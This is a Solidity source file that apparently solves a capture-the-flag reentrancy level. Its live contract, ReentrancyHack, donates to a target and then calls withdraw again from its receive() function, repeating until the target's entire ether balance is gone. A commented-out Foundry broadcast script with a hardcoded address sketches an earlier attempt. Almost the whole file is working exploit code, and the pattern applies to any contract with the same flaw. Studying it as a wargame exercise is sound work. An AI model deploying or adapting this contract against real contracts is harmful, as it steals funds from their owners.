// SPDX-License-Identifier: MIT
pragma solidity ^0.6.12;

import {Reentrance} from "z_levels/Reentrancy.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract Attack{    

//     Reentrancy public reentrancy;

//     constructor(address rerntrancyAddress){
//         reentrancy = Reentrancy(reentrancyAddress);
//     }

//     receive() external payable { 
//         while(true);
//         return;
//     }

// }

// contract ReentrancyScript is Script{

    

//     function run() external {

//         Attack attack = new Attack(0x73379d8B82Fda494ee59555f333DF7D44483fD58);
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         attack.reentrancy().donate{value: 2 wei}();
//         attack.reentrancy().withdraw(1 wei);
//         vm.stopBroadcast();

//     }
// }

contract ReentrancyHack{

    Reentrance reentrancy;


    constructor(address _target) public {
        reentrancy = Reentrance(payable(_target));
    } 

    function attack() external payable {
        reentrancy.donate{value: msg.value}(address(this));
        reentrancy.withdraw(0.001 ether);
    }

    receive() external payable {
        uint256 targetBalance = address(reentrancy).balance;

        if (targetBalance > 0) {
            uint256 withdrawAmount = targetBalance >= 0.001 ether
                ? 0.001 ether
                : targetBalance;

            reentrancy.withdraw(withdrawAmount);
        }
    }
}